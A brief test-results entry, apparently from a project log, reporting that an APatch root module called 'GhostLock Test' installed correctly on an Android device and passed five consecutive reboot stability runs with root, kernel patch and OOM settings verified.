- APatch module: bundled APatch busybox is automatically deployed; `GhostLock Test` module installed
  and shown in APModule UI
- 5 consecutive reboot tests (300 s dwell each): 5/5 passed
  - Every run `exit=0`, root/kernelpatch/oom=-1000 verified, no reboot during dwell
  - Result: `xz3/stability-results-20261221-230912.log`
